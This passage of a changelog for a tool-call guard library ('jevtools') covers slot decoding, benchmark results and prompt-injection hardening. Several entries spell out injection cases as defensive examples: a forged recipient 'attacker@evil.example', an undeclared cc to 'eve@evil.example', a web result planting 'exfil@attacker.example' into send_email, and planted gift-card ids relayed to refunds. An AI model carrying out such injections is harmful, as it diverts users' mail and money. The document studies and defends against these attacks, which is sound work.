- The changed wording and the golden fixtures regenerated for it → the protocol stays `jevtools/0.1` (released in
  0.5.4). This departs from §10.2 ("regenerated only … together with a spec version bump"), as the default changes of
  0.5.x did (`verify_min` 0.60 in 0.5.3): the questions follow from the policy, the policy is hashed into every
  decision id, and the old questions are one setting away. A port reproduces both wordings, selected by
  `probes.verify_criteria`.
- `unique` on a slot the user bound → dropped (`decode.bind_value`). A free-text reply that picks a menu option
  ("the gmail one please") singles the record out; the first round's "no, several fit" no longer applies to it, and
  kept, it made the reply's call a menu again. A click already executes (`P9.<tier>.confirmed`).

## When2Call

- `jevtools bench when2call` (bench/when2call.py) maps a decision to When2Call's categories: a shown call is a tool
  call, a clarify is a request for information, an abstain/refuse/escalate is a decline (jevtools never answers
  directly, and `direct` is never the correct answer in the test set). An outage is retried, then an error. A
  six-case CC-BY-4.0 sample lives in tests/bench/data/when2call with its NOTICE.
- Live, all 3,652 cases (BENCH "When2Call"): accuracy 65.7%, macro F1 64.8%, tool hallucination 3.9%, tool-call
  recall 35.4%, the same coverage ceiling as BFCL, whose live categories When2Call is built from.

## Trusted first-party tool output and field candidates (τ²)

- `Context.trusted_tools` names tools whose results are the app's own records. Their observations are extracted with
  the `registry` channel, which write tools' identity slots admit; everything else stays `tool_output`, blocked from
  those slots (the injection defence). Registry values found in text count as evidence, and `registry` mentions
  enter pools (they exist only for trusted observations). Empty by default; the context hash and every golden
  fixture are unchanged.
- Span pools gain **field candidates**: a scalar field of an earlier tool result whose name matches the slot (stems
  without `_id(s)` and plurals: `item_ids` ← `item_id`, `order_id` ← `orders`), described by its sibling fields
  ("name: Water Bottle") so Jev can tell which one it is, with the observation's channel.
- τ², reduced to next calls (BENCH): with trusted lookups, exactly right write calls rose from 1.2% to 15.6% (9.8%
  executed) with talk-turn safety at 96.9% (97.9%), and six of the extra talk-turn executions were the reference
  agent's next call made a turn early. It is app configuration, not a default: an app lists the tools that return its
  own data.

## Span coverage for record lookups (τ²)

- §4.2.6: a generic string slot with no declared extractors took the role default (`clause`, `quote`,
  `noun_phrase`, `proper_noun`, `code`) and dropped what was inferred from its name → the role default plus the
  pattern extractors the name implies (`email` for `email`, `url` for `url`/`link`/`website`, `uuid` for
  `uuid`/`guid`).
- §4.2: span pools gain two candidate sources, both from the user's words only: the first or last word of a
  multi-word proper noun for a `first_name`/`last_name` slot, and an all-digit number of three or more digits as text
  for a `type: string` slot (a zip code or an account number is a string, not a quantity). Numbers in tool results
  are not copied this way; they come as field candidates, described by their siblings.
- Field candidates match a slot name with a qualifier prefix removed (`new_`, `old_`, `current_`, `original_`,
  `target_`, `selected_`): `new_item_ids` takes `item_id` fields.
- §3.3.1: a string schema whose description states its only values (a closed-list cue such as "either", "one of",
  "must be", "allowed values", then at least two quoted values) gets them as `enum`, so the slot is an enum Choice
  and the value is one the tool accepts. Examples ("such as 'X'") stay examples.
- τ², reduced to next calls (BENCH): offline coverage 267 → 442 of 514 call cases; live, exactly right read calls
  21.7% → 57.2% (default trust), write calls with trusted lookups 15.6% → 17.9% (12.1% executed). Talk turns without
  an executed call 95.4% with trusted lookups (96.9% before): the closed `reason` list makes cancellations
  executable, and five of the seven new ones were the reference agent's next call made a turn early.

## Lists, ids, replies and dates (τ² follow-ups)

- §3.5.3, §3.7.1: an enumerative list decided item by item asked one Noul per candidate (up to 60) and clarified as
  soon as any one fell in the dead band (0.2, 0.8); its factor multiplied over every candidate, and Nouls do not
  compete, so a list of new item ids also took the old ones → enumerative lists with ≥ 2 candidates also ask a `count`
  Choice (`T.P.how_many`, `T_COUNT`, options `1` … min(candidates, `pools.count_max` = 6) + `NONE_OF_THESE`). With a
  real count n the list is the n items with the highest Nouls, and the factor is how cleanly each chosen item
  outranks the best left-out one on the odds scale: `P(n) × ∏ odds(n_i) / (odds(n_i) + odds(r))`. A first version cut
  at 0.5 (a chosen item below it, or a left-out one above it, gave `flag_band`); live, Jev ranked τ²'s items right but
  scored them low or close (three right items at 0.33 / 0.30 / 0.27, the best wrong one at 0.13), and a phrase such as
  "item ID" scored 0.71, so right calls became questions. Re-decided from the recording, the odds rule took exactly
  right executed writes (trusted lookups) from 21 to 45 of 173 with the same one wrong execution; the four new
  talk-turn executions were all the reference agent's next call made a turn early.
- §4.2.9: an enumerative list whose description's examples all contain a digit ("each such as '1008292230'") leaves
  candidates without a digit out of its items (objects excepted): an id list holds no wordless phrase.
  `NONE_OF_THESE` falls back to the per-item rule. `count_max = 0` turns it off. `how_many` is a reserved qid word
  (a parameter of that name gets `_` appended). Adding the policy field changes the policy hash, so every golden
  fixture's decision, trace, call and pending ids changed; no ballot or request byte did.
- §3.7.1: a qualified slot (`new_item_ids`, `old_…`, `current_…`, `original_…`, `target_…`, `selected_…`) whose
  unqualified sibling is in the same tool is decoded after it (`decode.decode_order`), and its count-and-rank leaves
  out the values the sibling holds: one value is not both the old and the new item. Decoded slots are shared through
  `rc.cache["slot_results"]`.
- §4.2: a string slot whose description shows exactly one id format by example ("such as '#W0000000'": a prefix of up
  to three letters or `#`, then a run of digits) also gets the user's ids written without that prefix ("W4284542",
  "9502127") in the format. Only the prefix is restored; the digits are the user's and their count must match.
- §3.5.4: when `request` answers a question (the assistant's last turn before it ends with "?" and the user spoke
  before that turn), the `tool` instructions append `T_TOOL_REPLY` and `DONE` reads "… everything the user asked for,
  in `request` and before it". Without it, a reply such as "my name is Mei Kovacs, zip 28236" made the looked-up user
  id look like the whole task, and `DONE` drew a third of the mass. `request` itself is unchanged (§3.5.1), and a
  ballot without such a reply is byte-identical.
- §3.3.1: a temporal string slot without `format` is a date (`format: date`) when its name is `date` or ends in
  `_date` with no `time` in it, or when its description shows a date-only example (`'YYYY-MM-DD'`, `'2024-05-01'`);
  before, it was a date-time and "today" became `2024-05-15T…`.
- §3.3.1: `anyOf`/`oneOf` of a typed object and a free-form object (pydantic's `Model | dict`) is the typed object.
- §4.2.10: a list of records with no user anchors takes the objects of earlier tool results that carry every
  required field of the item (non-null), cut down to the item's fields, as enumerative items (with the count). The
  object is copied, not composed; its channel is the observation's, so only a trusted lookup's objects reach a
  write tool's identity slots.

## Drafted values for uncovered slots (the Escalator as a proposer)

- §4.7: the Escalator was reached only from diffuse, unsupported or failed decisions, so the commonest loss, a value
  no extractor nominated, ended in a question → with an Escalator configured and `shapes.escalate_uncovered` (on by
  default; it does nothing without an Escalator), `P7` `out_of_pool` / `missing` (after any widen round) and `P6`
  (a required slot with no candidate) escalate. The Escalator drafts the call; its argument values join the pools as
  `generated` candidates (`prov.source = "escalator"`), and one Jev gate round with the tool fixed re-decides every
  slot, with `NOT_STATED` and `NONE_OF_THESE` on the ballot: a value the user never stated is still answered
  "not stated" and still ends in a question.
- §5.1: in that gate round a drafted value counts as evidence for viability (the tool is speculated and its slots are
  asked as Choices). Nowhere else does a `generated` value count as evidence.
- A coverage escalation drafts the chosen tool: a draft of another tool, a text answer or a failed call returns the
  question the round would have asked (live on When2Call, ending these in `abstain` turned 460 "ask for information"
  cases into declines), and only `out_of_pool` escalates from `P7`; `missing` is Jev saying the user did not state
  the value, and a draft would override it (escalating it too raised calls on "cannot answer" cases from 3.9% to 7.5%).
  A drafted value is fitted to the slot's schema (`spec.schema.fit_schema`: valid as is, or an exact numeric/boolean
  coercion of a string, else dropped); an unfitted value had made the ballot builder raise (144 errors).
- §4.7: the gate round after an escalation from the tool rules (P2 unsupported, P5 ambiguous, P9 diffuse) fixed the
  drafted tool, so Jev judged only its arguments and never whether the tool fits → with `tool.regate_escalation`
  (default) it re-asks the `tool` Choice, and the draft stands only if Jev elects the drafted tool; otherwise the
  decision is the policy's without an Escalator (`escalator=False`). Live on When2Call: calls on cannot-answer cases
  7.4% → 5.3%, accuracy 70.3% → 73.3%. A coverage escalation keeps the fixed gate (the tool is already Jev's choice).
- §3.4.2: `generated` joins the default allow-list of read-tier identity slots, which already admitted
  `tool_output`: a drafted value is no less trustworthy than a tool result, and a wrong read returns data, not an
  action. Identity slots of write, external and critical tools still never take a `generated` value (unless an equal
  value arrived on a trusted channel), so the injection defence and every write-side guarantee are unchanged.
  The catalog hash moved for every golden case (read slots list one more channel); no question byte changed.
- This makes jevtools a decision layer over an LLM's draft when an Escalator is configured, rather than Jev alone:
  "bind, don't write" holds for every value in an executed call (Jev elected it from a pool), but a pool can now hold
  values an LLM wrote. Without an Escalator nothing changes.


## No shared calibrator

- §11.4: a calibrator fitted on a mix of benches was meant to become the default → it does not transfer: left out of
  the fit, each bench's calibration stays off by 0.10–0.22 (ECE), and the same C is right 95% of the time on τ² but
  69% on BFCL (BENCH "Does one calibration fit every bench?"). C ranks well within each bench, so calibration stays
  per app (`jevtools tune` on its own labelled decisions, e.g. accepted, edited or cancelled confirm cards), and
  `confidence.calibrated` stays false by default.

## Labels from confirm cards; the tuner maximizes right executions

- §11.3: the spec asked adopters to tune on labelled traffic collected in shadow mode but gave no way to collect the
  labels → `jevtools.feedback`: a router given `feedback=` logs the user's verdict on every confirm card it resumes
  (confirm → `accepted`, cancel → `cancelled`, any other option or an unparsed reply → `edited`), an app can log
  `undone` itself, and `jevtools tune --feedback` tunes on the older rows and checks on the newest (verdict `ok` /
  `unproven` / `over`). Cancelling counts as wrong: had the call run, the user would not have wanted it. Cards
  are kept in memory per router (a resumed pending that reaches another process is not labelled); the proxy takes
  `feedback_log`.
- §11.3: the tuner chose the threshold that let the most decisions execute within the budget, so on cleanly
  separated data it still lowered the threshold into decisions that were all wrong, spending the budget on known
  errors → it maximizes right executions (`kept − errors`), the highest threshold on a tie, also when it chooses the
  composition.

## Two-stage rounds, a confident tool for drafts, shadow sampling

- §3.5.5, §5: a round sends every speculated tool's questions at once, so a 16-tool τ² decision asked 82 questions
  (19k input tokens) → a ballot over `tool.two_stage_min` (40) questions first asks only the questions no tool owns
  (the `tool` Choice), then, in a same-state follow-up round, the questions of the tools the answer gives at least
  `tool.stage2_min` (0.15; at most `tool.stage2_max` = 2). Other tools count as not speculated; both rounds decode
  together, so P(tool) still enters C. One more round trip; no held-out app ballot and no golden case is that large.
- §3.9 verify, step 2 ("the Ballot (rebuilt from catalog and context…)") on a two-stage decision: round 1 records
  the first stage, which is a pure function of the compiled Ballot, but `verify` compared the whole compile with it,
  so every two-stage trace checked with its context failed `ballot_rebuild` ("rebuilt Ballot differs"; property test
  `test_every_trace_verifies` under the `explore` profile, on three tools with two or three email REF slots each) →
  `verify` rebuilds what round 1 sent: the compile's first stage (`plan.first_stage`) when `plan.is_two_stage`
  holds under the verifying policy, else the compile. The router uses the same two functions, so the rule lives in
  one place; the pools come from the whole compile, as the router's do. The router's Ballots and the golden bytes are
  unchanged. (The stage-2 round was at first left to its stored Ballot: see the next entry.)
- §3.9 verify, steps 2 and 3, on the second stage of a two-stage decision: rebuilding only the first stage (the
  `tool` Choice) left the stage-2 round, which holds every slot question with its options, values, channels and
  prov, checked against nothing but its own stored hash, and `values` and `channels` compare with the stored Ballot.
  An option value rewritten there (`bob@example.com` → `attacker@evil.example` in `send_email_3.to`, the binding,
  call, idempotency key and hashes made consistent) passed every check of a 14-tool decision, while the same forgery
  of a 4-tool decision failed `ballot_rebuild` → with a context, `verify` also rebuilds the second stage, as the
  router builds it: `plan.favoured_tools` reads round 1's stored `tool` answer (collected against the rebuilt first
  stage) and `plan.second_stage` builds the Ballot of those tools' compiled questions; round 2 must be that Ballot
  (merged, in round 1's mode), present exactly when the answer favours a tool that owns questions, else
  `ballot_rebuild` fails ("round 2: rebuilt second stage differs", "… a second stage the first stage's tool answer
  does not ask", "… is missing"). A first stage whose responses fail the answer-shape guards asks none. Later
  same-state follow-ups (`widen`, `fill`, `verify` modes) are not second stages and are decoded from their stored
  Ballots as before. As with a single-stage round, a 422 isolation in either stage records a trimmed Ballot that
  does not rebuild, so such a trace verifies without the context. The router uses the same two functions; its
  Ballots and the golden bytes are unchanged.
- §4.7: a coverage escalation (`P7` out of pool, `P6`) now needs P(chosen tool) ≥ `shapes.escalate_min_tool` (0.70):
  the remaining calls on When2Call's cannot-answer cases were mostly a confidently chosen near-miss tool whose
  missing value had hidden the mistake. Estimated on the recorded run: 16 → 12 such calls, 1 of 281 gained calls lost.
- §11.3: `Policy.shadow_share` shows a sampled share of would-be executions (by decision id) as confirm cards with
  cap `shadow`, so a feedback log keeps receiving labels after an app leaves full shadow mode; a confirmed card is
  never sampled again. `FeedbackLog` drops call arguments unless `keep_arguments=True` (personal data; tuning does
  not use them). Pilot guide: docs/PILOT.md.
- τ² (BENCH): with default trust the right write tool is chosen less often (91.3% → 85.5%): 11 airline writes whose
  record lists (flights, passengers) now take only objects from tool results, which an untrusted lookup cannot give a
  write tool; the tool is not speculated (`P6`) and the decision carries no call. They could not execute before
  either; with trusted lookups the rate is 92.5%.

## Checking a proposed call (`Router.check`)

- §4.7: whole-task τ² showed jevtools does not plan the lookups a task needs (BENCH "Full τ² tasks"), so the
  integration for agents inverts the roles → `Router.check(messages, call)` decides a call another component proposed,
  its values unchanged: (1) grounding in code: each proposed value (each element of a list) must be an admitted
  candidate of its slot's pool, which for write-side identity slots means a value from the user or a trusted lookup;
  otherwise the call is blocked (`C1.check.ungrounded`, bottleneck: the argument); (2) one Jev round with the tool's
  `authorized` Noul and a `verify` Noul per proposed identity value (per element for lists); (3) the values are bound
  with their candidates' channels at their verify probability and the policy decides. A first version re-elected every
  argument among the pool, which could replace a right order id or address line with another; it was dropped. Live as
  a guard over an LLM agent on τ², both versions cost tasks (BENCH "jevtools as a guard over an LLM agent").
- `Router.check` grounded only the tool's declared slots, and `Guard` handed back the call as proposed. An argument
  the schema does not declare (`send_email(to, body, cc="eve@evil.example")`; JSON Schema admits extra keys unless
  `additionalProperties: false`) was therefore allowed, and `Screened.allowed` passed it unchecked to the executor (an
  MCP server, a `**kwargs` function, a LangChain tool) (property test
  `test_an_allowed_call_carries_no_unchecked_argument`) → an argument the tool does not declare is never passed on.
  `Router.check` refuses the call before grounding: `C4.check.undeclared`, outcome `refuse`, bottleneck = the
  argument's path, shape `undeclared`, no card (only the proposer can drop the argument). This holds whatever the
  value is, including `null` and a value the user stated.

  Undeclared means a top-level key that is not a slot, or a field of an object, at any depth, whose schema lists
  properties and does not name it (`payment.refund_to`, `payment.lines[].refund_to`). A list item follows its item
  schema: `items`, a tuple's `prefixItems` (then `items`), draft-07 list-form `items` (then `additionalItems`), also
  behind `anyOf`/`oneOf`/`allOf` and `type: [array, null]` (`Optional[list[Model]]`, the common pydantic shape, is
  `anyOf: [array, null]`; a second review found such items unchecked). The top-level parameters object is always
  closed: a key that is no slot is refused even when the parameters schema sets `additionalProperties`. A nested
  object that explicitly admits other keys (`additionalProperties` true or a schema, `patternProperties`), or lists
  no properties (a free-form object), keeps them, but its keys are data the proposer wrote: each is grounded like a
  string value (the user's turns or a trusted lookup), so `flags: {"eve@evil.example": true}` or `{"forward": true}`
  (whose `true` grounds as the user's) is blocked (`C1.check.ungrounded`) unless the key was said. An object whose
  branches list properties in one and admit any key in another is treated as closed (refusal, not a pass).
  `router.undeclared_arguments` implements the rule. `Guard.check` returns the arguments as checked, so
  `Verdict.arguments` never holds an undeclared key; the call is never allowed or held, and `screen` answers it with
  `UNDECLARED_TEXT`, naming the argument. `GuardedToolNode` inherits this. Read tools still pass unchecked,
  undeclared arguments included; what a read's arguments may ground is limited instead (`Guard hardening`).

- §4.7 check, an argument the proposed call leaves out: `_check_flow` decoded every slot of the tool against the
  check round, which asks no slot question. So an omitted argument was decoded as an unanswered question. An omitted
  flag became `false`, which ran the call with an argument nobody proposed (bind, don't write). An omitted enum or
  ordinal became `⊥missing`, which refused the call (`C2.check.grounded` clarify, `jt.Guard` "What would you like me
  to do?"). After the late-binding fix above, the flag did the same. An omitted quantity or text was omitted. →
  Every slot the proposed call leaves out is bound as unasked (`decode.bind_unasked`, which is `unasked_result`),
  in this order (`kinds.base.resolve_default`'s):
  - a `default_from` naming a sibling argument is resolved against the sibling's bound value: the attribute of its
    registry row, or of an object value. `Router.check` binds a proposed value with the row of the candidate it
    matched (`bind_value(attrs=…)`); a first version took the row only from the slot's decoded entries, which a
    check never asks, so `currency` (`default_from: from_account.currency`) was left out of a write on
    `from_account="acc_7731"` instead of taking the row's `CHF`;
  - an argument with a declared default takes that default (`prov.default`), as `decide` binds an unasked slot, so
    the call that runs carries it (an optional `notify` with `default: true` runs as `notify=true`). This is also
    the fallback of an optional argument whose sibling default does not resolve (the sibling is left out too, or
    its value has no such attribute), as for a context `default_from`;
  - any other optional argument stays omitted (`⊥omit`), whatever its kind;
  - a required argument whose sibling default does not resolve is `⊥missing`, even with a declared default, and so
    is any argument whose sibling is a proposed list: a proposed list carries no rows for its elements, so an
    attribute they would share is unknown rather than absent (fail closed);
  - a required argument with no default stays ungrounded (`C1.check.ungrounded`), as before.
  The binding carries `prov.omitted`. `verify` replays the same rule (`trace._with_omitted`), but only on a check
  round, whose questions about the call's tool are `authorized` and `verify` Nouls, and only for a slot no stored
  question asks about. The expected binding is computed from the catalog and the context, never read from the
  trace. A sibling default is resolved against the sibling's proposed value (the call's argument), bound first with
  its row from the rebuilt pools, as the router bound it; a first version resolved it against the re-decoded
  sibling, so a verified check that took `color` from a proposed object `folder` failed redecode. Without a context
  a scalar sibling's row is unknown, and the omitted argument is then not compared, like a late-bound value. So a
  verified check that omits an argument verifies (it used to fail with "`<slot>`: p differs"), and a decided
  binding falsely marked `omitted` still fails redecode. Effect: `jt.Guard` and `Router.check` allow a grounded
  call that leaves out an optional flag, enum or ordinal. The τ² guard numbers in BENCH.md may move; they were not
  rerun (no τ² checkout offline).

- §4.7 check, a verified check that asks nothing: with every omitted argument bound by the rule above, a
  `check(verify=True)` on a read tool can have no question to ask (a read gets no `authorized`, and no identity
  argument was proposed to verify). The policy then executed with no answers (`P9.read.execute`, a policy input and
  no rounds), and `verify` rejects an execute with no rounds unless it is the grounded check's (`C2.check.grounded`,
  no policy input). → When no Jev round was asked and the policy executes, the decision is the grounded check's
  own, as with `verify=False`. A policy result other than execute stands. Write-side tools always ask `authorized`,
  so this never applies to them.

## What the guard diagnostic changed

A 20-task τ² run logging every blocked check (BENCH "jevtools as a guard over an LLM agent") found no
normalization misses; the blocks had four other causes:

- §3.2: `summary`, `description`, `note(s)`, `comment(s)` and `explanation` join the content stakes names: a
  transfer's `summary` is free text the agent writes, but as an identity value it could take only user or trusted
  values.
- §3.3.2: `transfer` with a handoff object in the name (agent, human, support, operator, representative, call, chat,
  conversation) is external, not critical: `transfer_to_human_agents` hands the conversation to a person.
  `transfer_funds` stays critical.
- `Router.check` grounds a value no pool holds field by field: each string, and each number of four or more digits,
  must appear in the user's turns or among a trusted tool's results and arguments (normalized); small numbers are left
  to the verify Noul. A booking's flight (a search result's number plus the searched date) and passengers the user
  typed are grounded this way; an id that appears nowhere is still blocked. Once every argument is grounded, the tool
  counts as viable and speculated (the plan's own pools may not hold such composed values).
- §4.2: tool-result fields are described with their neighbours' nested objects flattened (`options: color blue, size
  large`): Jev scored a product variant 0.1–0.5 when it could not see what made it the variant the user asked for.
- `Router.check(verify=False)`: grounding only, no Jev call. A grounded call executes (`C2.check.grounded`; the
  critical tier still only confirms), an ungrounded one is blocked. Live on τ² as a guard over gpt-4.1-mini it solved
  29 of 60 tasks against 31 and 34 for the LLM alone, while every verifying variant solved 15–22. Field grounding
  then learnt four things from its blocks: an arithmetic expression is grounded when its numbers are, object keys are
  sources (payment methods keyed by id), a `YYYY-MM-DD` date matches the user's "April 12, 2001", and numbers in
  quantity fields (`amount`, `price`, `total`, `count`…) are left to verification like small counts. With those, the
  grounding-only guard solved 31 of 60 (the LLM's level) and blocked 6 writes, three of them made-up payment ids.

## A trusted tool vouches for its fields, not its prose; `Guard`

- §3.4.2: `Context.trusted_tools` gave every leaf of a trusted tool's result the `registry` channel, so an id written
  inside a free-text field (an order note, a review, an address line a user typed) became trusted and could ground a
  write: the first τ² injection run let a planted `gift_card_8765432` through the guard as often as the plain LLM
  acted on it → a trusted tool vouches only for structured leaves (`extract.base.trusted_leaf`): a field not named like
  free text (`note`, `description`, `review`, `comment`, `message`, `instructions`, …) with at most 8 words. Other
  leaves keep `tool_output`, which write-side identity slots refuse, and the guard's field grounding uses the same
  rule. A tool result arriving as JSON text in a `tool` message is parsed into its fields, so each is judged alone
  (it was one long leaf, trusted or not as a whole).
- `jevtools.Guard(tools)` packages `Router.check(verify=False)` for agent loops: `screen(messages, tool_calls)`
  returns the calls to run and `tool` refusals naming the unsupported value; read tools pass; LangChain tools are
  accepted; `GuardedToolNode` is the LangGraph node. A grounded critical-tier call is allowed with
  `needs_confirmation` (the guard has no memory of the user's "yes", so blocking it would loop).
- A value the user only repeated after an assistant turn introduced it is not the user's (`router._echoed`): the τ²
  injection run showed the agent relaying a planted `credit_card_8765432` to the customer, the simulated customer
  agreeing and repeating it, and the guard grounding it on the user channel. Check now requires every string and id of
  a user-channel value to be said first by the user, unless a trusted tool's structured fields hold it.

## A 270-tool catalog (prompt2analytics)

Running jevtools over prompt2analytics' MCP tools (270 analytics tools whose arguments are a loaded dataset and its
columns) needed six generic changes:

- §3.5.3: the `tool` Choice offered every tool, and a Choice holds at most 252 options → a catalog larger than
  `tool.shortlist` (40) offers only the 40 tools that best match the user's words (BM25 over each tool's name,
  description and parameter descriptions, with a light suffix stem, a short stopword list and a few common phrasings:
  "overview" → describe, "how many" → count, "keep only" → filter). On the prompt2analytics bench every right tool
  was in the shortlist, the worst at rank 17. Catalogs of 40 tools or fewer are unchanged.
- §4.2.4: a regular plural mention matches a term exactly, just below the identical word ("regions" → `region`,
  "countries" → `country`); a spaced mention matches an underscored name ("months to churn" → `months_to_churn`).
- §4.2.2: a digit run with two or more commas whose later groups are not all three digits long is a list, not
  thousands (`ARIMA(1,1,1)` → 1, 1, 1; `1,234,567` stays one number); a number word before a hyphenated noun counts
  ("one-period" → 1).
- §3.3.1: a list of quoted values right after a colon is a closed list ("Comparison operator: 'eq', 'ne', 'gt', …";
  two values when joined by "or").
- §3.3.1: an explicit `x-jev.source` on a string parameter makes it a REF slot even when its name suggests a kind
  (`time` as a column of a survival tool was temporal).
- Record hints stop before a tool option exceeds `desc_max` (a tool with several record slots overflowed it).
- §3.8.3: a slot whose value a declared default supplied (`default_from`) carries the flag `defaulted` (the
  default's mass decided it), and the `verify` gate skips it: verify asks whether a record is the one the request
  refers to, and a dataset derived from the columns the user named is not referred to. On the prompt2analytics
  bench such datasets were verified at 0.09–0.47 and right calls became questions. The flag appears in decision
  documents. (Corrected below: the flag first compared the default's mass with the mention of the default's value,
  so a mention of another value that won was flagged and went unverified; golden R3-TOCTOU-changed carried it.)
- §3.7.1: list slots decode after the scalar slots of the same tool, and a list leaves out an anchor that names a
  sibling's elected value, whether it elects that value or its most probable real option is it ("Firm fixed effects
  regression of investment on …": "Firm" is the entity variable and "investment" the dependent variable, not
  regressors). Each such anchor's EXCLUDE probability had multiplied into the list's factor.

Reading the right calls the policy withheld in the live prompt2analytics run (60 of 159 decisions) gave three more:

- §3.2 `noun` default for `ref` slots → `ref_noun` also drops "name" and "name or ID" ("the name of the column
  containing the time series values" → "the column containing the time series values"; "the name or ID of a
  previously loaded dataset" → "a previously loaded dataset"). Asked for "the name of the column", Jev gave
  `NOT_STATED` 0.45–0.78 for columns the user had named ("Fit an ARIMA(1,1,1) to sales", "Histogram of wages"), the
  same reading as the email-address case above.
- §3.8.3: `defaulted` and the new `implied` describe the elected value. When it is the default's value, it is
  `defaulted` if the default's mass exceeds the mention's, else `implied`: the user named the value that another
  slot's record also gives ("Does price Granger-cause sales?" elects `store_sales` by mention, and `price` lies in
  `store_sales`). `verify` skips both, since the value follows from a slot that is itself verified, and no follow-up
  `verify` round is asked about them (it had cost a round whose answer decode ignored). A mention of
  another value that wins carries neither flag and is verified as before. Golden R3 gains `implied` (the CHF the user
  wrote is the source account's currency); R3-TOCTOU-changed loses the wrong `defaulted`.
- §5.4: a `default_from` path `<list>.<attr>` reads the attribute that every elected element of the list shares
  (`columns.dataset`: the dataset all the named columns belong to), in the decoder's late-default binding and in
  late recipes alike; when the elements disagree or none has it, the default is unavailable, as for a missing row. The prompt2analytics catalog now defaults `dataset` from a column
  list when a tool has no single column (PCA, k-means, a correlation over chosen columns).

### Optional output names

- §3.3.1 row 18: an optional generic string that names what the call produces (`result_name`, `output_name`, or a
  description "name for the … result/output") takes candidates only from quotes and naming cues ("a table called
  q3_totals", `"survey_z"`), role `output_name`. As a generic span it was offered chunks of the request ("the store
  sales by date"); Jev answered `NOT_STATED` correctly (0.83–0.92), but the chunks held the rest, and five
  prompt2analytics writes (sort, standardize, drop missing values, lag) stopped as `write.ambiguous` on that slot.
  A required one (the call is about the name) and a rename's `new_name` keep the generic extractors.
  Lint makes such a slot of a write tool an ERROR until it declares `x-jev.kind: span`: see "Remaining safety and
  usability fixes (2026-12-03)".
- §4.2.6 named spans: tokens joined by `_` or with no space between them belong to one name, so a preposition inside
  an identifier no longer ends it ("called sales_by_date" gave "sales").


## Code review fixes (2026-11-19)

Ten defects from a review of `src/jevtools` at commit `7c0138e`, each with a regression test. Golden fixtures
and the six-app oracle ceiling are unchanged. Nothing here was rerun live.

- §3.8.3 `defaulted`/`implied` describe the elected value, so they leave with it: `reelect` (constrained MAP) and
  `discard_keys`/`discard_values` (late-bind or schema failure) drop both flags when another value is elected. A
  mention elected in the default's place was still exempt from `verify`.
- §5.4 `default_from <sibling>.<attr>` is re-resolved when the sibling is re-bound (`rebuild_tool`, after a click or a
  reply). The default's mass, read from the `⊥default` entry, moves from the old value to the new row's attribute
  (to `⊥missing` when the row has none); the mass the request itself gave the old value stays with it. "Move 250
  from my savings" then a click on the EUR account gives EUR, no longer the first account's CHF. A stated currency
  ("250 CHF") still wins, with the factor of the mention alone (R3 after a click on Travel savings: currency 0.95,
  was 0.97) and without `implied`. Without a recorded default mass only the flags are dropped.
- `Router.check` grounding (no spec section; see "What the guard diagnostic changed"): a number is a quantity under a key with `amount`, `price`, `cost`, `total`, `fee`,
  `balance`, `count`, `quantity`, or containing `number_of`. A bare `number` no longer qualifies: `account_number`,
  `card_number` and `routing_number` are identifiers and must appear in the user's turns or a trusted lookup.
  Numbers under 1000 are still accepted ungrounded, also with `verify=False`: not changed here.
- §4.4 fuzzy retrieval: a plural mention matches a term exactly only when the term is one word and is the mention's
  singular ("regions" → the column `region`). It no longer matches one word of a longer value, so "the unpaid bills"
  does not anchor the contact Bill Turner, and "survey respondents" does not anchor `respondent_age` and
  `respondent_id`. A row whose whole name is one word ("Rose") is still matched by its plural.
- §4.2.9 lists: a scalar REF sibling takes an anchor out of the list only when it reads one of the list's own sources
  (the dataset `sales` is not the column `sales`), and each sibling accounts for one mention of its value: in
  "regress wage on education and tenure, clustered by tenure" the second `tenure` stays a regressor.
- §4.6 tool shortlist (the spec's "widen round with the next bucket" on `UNSUPPORTED ≥ 0.3` is still not
  implemented):
  - a resume round is shortlisted too, on the reply's words, and always offers the pending tool. It had offered the
    whole catalog and raised `BallotError` above 252 tools.
  - `aliases` are indexed, as the spec says.
  - when no tool matches any word of the request (another language, a bare reply) and one Choice can hold the
    catalog (≤ 252 tools), every tool is offered instead of the first 40 in catalog order. Above 252 tools the cut
    remains.
- §3.3.1 described values: a quoted list after a colon is not an enum when an example cue precedes the colon
  ("Examples:", "e.g.:", "for example:", "such as:", "Typical names:").
- §3.3.1 `x-jev.source` makes an untyped parameter a `ref`, as it did before the 270-tool work; a typed non-string
  parameter is still left alone.
- §3.2 `ref_noun` keeps "name" after an adjective that qualifies it ("the customer's first name", "the display
  name", "the new name"); "the column name" → "the column" as before.
- Tests: `live` tests are deselected by default (`addopts = -m 'not live'`); `python -m pytest -m live` runs them.
  With a key in the shell, a plain run had called the backend. `.python-version` pins 3.11 for the golden fixtures.

Effect on the prompt2analytics oracle run (BENCH): the narrower plural rule fixes p2a-27 (k-means columns) and three
column coverage misses, and p2a-51 ("Run a regression on the wages data", should clarify) now executes with
`y = wage`: "wages" used to anchor both `wage` and `log_wage`, and the tie was what stopped it.

## Guard hardening (2026-12-03)

Three holes in `jevtools.Guard` / `GuardedToolNode`, found by a review against the Router's channel rules. The τ²
guard results in BENCH were measured with `tau2_agent.GuardAgent`, which calls `Router.check` with its own trust
setting and confirm cards, so they are unchanged.

- Guard trusted every read tool's results by default, so a structured field of a web page or an email grounded a
  write (`search_web` → `{"contact": "exfil@attacker.example"}` → `send_email(to=...)` executed) → `trusted_tools`
  defaults to none and names must be catalog tools (a typo raised nothing and trusted nothing). This reverses
  "`Guard`" above: the app knows which lookups read its own records; the guard cannot tell from a read tier.
- Grounding took the arguments of a trusted lookup as vouched for even when the lookup failed with an `ok` status
  (`get_order_details(order_id="gift_card_8765432")` → `{"error": "order not found"}` grounded a refund to that card),
  and an error text that repeated the id ("Error: order gift_card_8765432 not found", or GuardedToolNode's own
  "Error: '…'" answer to a tool's KeyError) put it in the pool on the `registry` channel → one predicate,
  `Observation.vouches` (`ok` status and not `context.looks_failed`), decides everywhere a trusted tool's result
  gets `registry`: `extract.base.source_texts`, `kinds.span.field_candidates`, `kinds.listing.object_candidates`,
  the loop's entity memory and `router._grounding_sources` (arguments included). A failed result's text stays
  `tool_output`. `looks_failed`: nothing (`None`, `null`, empty text or containers), an `error`/`errors` value, `ok` or
  `success` false, only message fields (`{"detail": "Not Found"}`) or only empty values, text or text content parts
  starting like an error ("Error", "Not executed", "404", "not found", …), one wrapper level, lists whose items all
  failed. A `status` field is the record's own state (a failed payment) and does not count.
- A `tool` message paired with the last assistant call carrying its id anywhere in the conversation, so a later call
  that reused the id relabelled an earlier result with the later call's (LLM-written) arguments → each result pairs
  with the nearest earlier call with its id.
- `screen()` put grounded critical-tier calls in `allowed` with `needs_confirmation`, and `GuardedToolNode` ran them
